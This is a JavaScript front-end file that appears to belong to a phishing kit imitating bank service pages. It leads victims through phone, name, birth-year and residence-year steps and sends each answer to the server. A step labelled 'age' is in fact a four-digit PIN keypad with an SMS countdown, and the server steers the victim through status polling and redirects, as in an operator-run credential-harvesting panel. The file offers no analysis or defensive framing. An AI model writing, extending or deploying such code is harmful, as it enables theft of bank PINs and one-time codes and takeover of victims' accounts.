const step = document.body.dataset.step;
const statusMessage = document.getElementById("statusMessage");
const submitButton = document.getElementById("submitStepButton");
const fieldError = document.getElementById("fieldError");
const query = new URLSearchParams(window.location.search);
const clientId = query.get("client");
const service = window.location.pathname.split("/")[2] || "acordbank";
const serviceRoot = `/services/${service}`;
const routeByStatus = {
  phone: `${serviceRoot}/phone.html`,
  waiting: `${serviceRoot}/waiting.html`,
  welcome: `${serviceRoot}/welcome.html`,
  name: `${serviceRoot}/name.html`,
  birth_year: `${serviceRoot}/birth-year.html`,
  age: `${serviceRoot}/age.html`,
  residence_year: `${serviceRoot}/residence-year.html`,
  approved: `${serviceRoot}/approved.html`,
  unavailable: `${serviceRoot}/unavailable.html`
};

let pollHandle = null;
let smsTimerHandle = null;
let smsTimerEndsAt = 0;
const SMS_TIMER_DURATION_MS = 5 * 60 * 1000;

const refreshClientState = async () => {
  try {
    await loadClient();
  } catch (error) {
    // Ignore transient fetch errors and wait for the next refresh tick.
  }
};

const formatSmsTimer = (remainingMs) => {
  const totalSeconds = Math.max(0, Math.ceil(remainingMs / 1000));
  const minutes = Math.floor(totalSeconds / 60);
  const seconds = totalSeconds % 60;
  return `${minutes}:${String(seconds).padStart(2, "0")}`;
};

const updateSmsTimer = () => {
  if (step !== "age") return;

  const timerValue = document.getElementById("smsTimerValue");
  const timerProgress = document.getElementById("smsTimerProgress");
  if (!timerValue || !timerProgress || !smsTimerEndsAt) return;

  const remainingMs = Math.max(0, smsTimerEndsAt - Date.now());
  const progress = Math.max(remainingMs / SMS_TIMER_DURATION_MS, 0);

  timerValue.textContent = formatSmsTimer(remainingMs);
  timerProgress.style.width = `${Math.max(progress * 100, 0)}%`;

  if (remainingMs <= 0 && smsTimerHandle) {
    clearInterval(smsTimerHandle);
    smsTimerHandle = null;
  }
};

const initSmsTimer = () => {
  if (step !== "age") return;
  if (!document.getElementById("smsTimerValue") || !document.getElementById("smsTimerProgress")) return;

  smsTimerEndsAt = Date.now() + SMS_TIMER_DURATION_MS;
  updateSmsTimer();

  if (smsTimerHandle) {
    clearInterval(smsTimerHandle);
  }

  smsTimerHandle = setInterval(updateSmsTimer, 1000);
};

const setStatus = (message, type = "") => {
  if (!statusMessage) return;
  statusMessage.textContent = message;
  statusMessage.className = "status";
  if (type) statusMessage.classList.add(`is-${type}`);
};

const setFieldError = (message = "") => {
  if (fieldError) {
    fieldError.textContent = message;
  }
};

const getDefaultButtonLabel = () => (step === "age" ? "Confirm" : "Continue");

const setButtonState = (isReady, label = getDefaultButtonLabel()) => {
  if (!submitButton) return;
  submitButton.textContent = label;
  submitButton.disabled = !isReady;
  submitButton.classList.toggle("is-inactive", !isReady);
  submitButton.classList.toggle("is-ready", isReady);
};

const validateStepValue = (value, showError = true) => {
  const text = String(value || "").trim();

  if (!text) {
    if (showError) {
      setFieldError("");
    }
    return false;
  }

  if (step === "name") {
    if (text.length < 2) {
      if (showError) {
        setFieldError("Name must contain at least 2 characters.");
      }
      return false;
    }

    setFieldError("");
    return true;
  }

  const digits = text.replace(/\D/g, "");

  if (!digits.length) {
    if (showError) {
      setFieldError("Please enter digits only.");
    }
    return false;
  }

  if (step === "age" && digits.length < 3) {
    if (showError) {
      setFieldError("Enter at least 3 digits.");
    }
    return false;
  }

  setFieldError("");
  return true;
};

const redirectToStatus = (status, currentClientId) => {
  const page = routeByStatus[status];
  if (!page) return;

  const target = `${page}?client=${currentClientId}`;
  const current = `${window.location.pathname}${window.location.search}`;
  if (current !== target) {
    window.location.replace(target);
  }
};

const loadClient = async () => {
  if (!clientId) {
    window.location.replace(serviceRoot);
    return null;
  }

  const response = await fetch(`/api/client/${clientId}?t=${Date.now()}`, {
    cache: "no-store"
  });
  const data = await response.json();

  if (!response.ok || !data.ok) {
    window.location.replace(serviceRoot);
    return null;
  }

  if (data.client.status !== step) {
    const fallbackTarget = `${routeByStatus[data.client.status] || routeByStatus.phone}?client=${clientId}`;
    const target = data.client.redirectUrl || fallbackTarget;
    const normalizedTarget = target.replace("/services/milliy/", `${serviceRoot}/`);
    const current = `${window.location.pathname}${window.location.search}`;

    if (current !== normalizedTarget) {
      window.location.replace(normalizedTarget);
    }
    return null;
  }

  if (data.client.currentError && step !== "waiting") {
    setStatus(data.client.currentError, "error");
  }

  const field = document.getElementById("stepValue");
  if (field) {
    setButtonState(validateStepValue(field.value, false));
  }

  return data.client;
};

const prepareInputMasks = () => {
  const field = document.getElementById("stepValue");
  if (!field) return;

  if (step === "age") {
    field.addEventListener("input", () => {
      field.value = field.value.replace(/\D/g, "");
      updateAgePinUi();
      setFieldError("");
      setButtonState(validateStepValue(field.value, false));
    });
    return;
  }

  if (step === "name") {
    field.addEventListener("input", () => {
      field.value = field.value.replace(/\s+/g, " ").replace(/^\s+/, "");
      setFieldError("");
      setButtonState(validateStepValue(field.value, false));
    });
    return;
  }

  field.addEventListener("input", () => {
    field.value = field.value.replace(/\D/g, "");
    setFieldError("");
    setButtonState(validateStepValue(field.value, false));
  });
};

const updateAgePinUi = () => {
  if (step !== "age") return;

  const field = document.getElementById("stepValue");
  const dots = Array.from(document.querySelectorAll(".pin-dot"));
  const value = String(field?.value || "");

  dots.forEach((dot, index) => {
    dot.classList.toggle("is-filled", index < value.length);
  });
};

const initAgeKeypad = () => {
  if (step !== "age") return;

  const form = document.getElementById("stepForm");
  const field = document.getElementById("stepValue");
  const keypad = document.querySelector(".pin-pad");
  if (!form || !field || !keypad) return;

  updateAgePinUi();

  keypad.addEventListener("click", (event) => {
    const key = event.target.closest(".pin-key");
    if (!key || key.hasAttribute("disabled")) return;

    const action = key.dataset.action;
    const digit = key.dataset.digit;
    const current = String(field.value || "");

    if (action === "delete") {
      field.value = current.slice(0, -1);
    } else if (digit && current.length < 4) {
      field.value = `${current}${digit}`;
    } else {
      return;
    }

    updateAgePinUi();
    setFieldError("");
    const isReady = validateStepValue(field.value, false);
    setButtonState(isReady);

    if (String(field.value).length === 4) {
      window.setTimeout(() => {
        if (String(field.value).length === 4) {
          form.requestSubmit();
        }
      }, 120);
    }
  });
};

const initPasswordToggle = () => {
  const toggle = document.getElementById("togglePassword");
  const field = document.getElementById("stepValue");
  if (!toggle || !field) return;

  toggle.addEventListener("click", () => {
    const isPassword = field.type === "password";
    field.type = isPassword ? "text" : "password";
    toggle.setAttribute("aria-label", isPassword ? "Hide text" : "Show text");
  });
};

const handleSubmit = async (event) => {
  event.preventDefault();

  const field = document.getElementById("stepValue");
  const value = field ? field.value.trim() : "";
  if (!validateStepValue(value)) {
    setStatus("Please fill in the field.", "error");
    return;
  }

  setButtonState(false, "Loading...");
  setStatus("");

  try {
    const response = await fetch(`/api/client/${clientId}/submit-step`, {
      method: "POST",
      headers: {
        "Content-Type": "application/json"
      },
      body: JSON.stringify({ step, value })
    });

    const data = await response.json();
    if (!response.ok || !data.ok) {
      throw new Error(data.message || "Submit failed.");
    }

    window.location.href = data.redirectUrl;
  } catch (error) {
    setStatus("Could not submit. Please try again.", "error");
    setButtonState(validateStepValue(value));
  }
};

const init = async () => {
  const field = document.getElementById("stepValue");
  if (field) {
    field.value = "";
    field.setAttribute("autocomplete", "off");
  }

  if (submitButton) {
    setButtonState(false);
  }

  await refreshClientState();
  prepareInputMasks();
  initPasswordToggle();
  initAgeKeypad();
  initSmsTimer();
  updateAgePinUi();

  const form = document.getElementById("stepForm");
  if (form && submitButton) {
    form.addEventListener("submit", handleSubmit);
  }

  pollHandle = setInterval(refreshClientState, 1000);
};

window.addEventListener("beforeunload", () => {
  if (pollHandle) clearInterval(pollHandle);
  if (smsTimerHandle) clearInterval(smsTimerHandle);
});

window.addEventListener("focus", refreshClientState);
window.addEventListener("pageshow", refreshClientState);
document.addEventListener("visibilitychange", () => {
  if (!document.hidden) {
    refreshClientState();
  }
});

init();
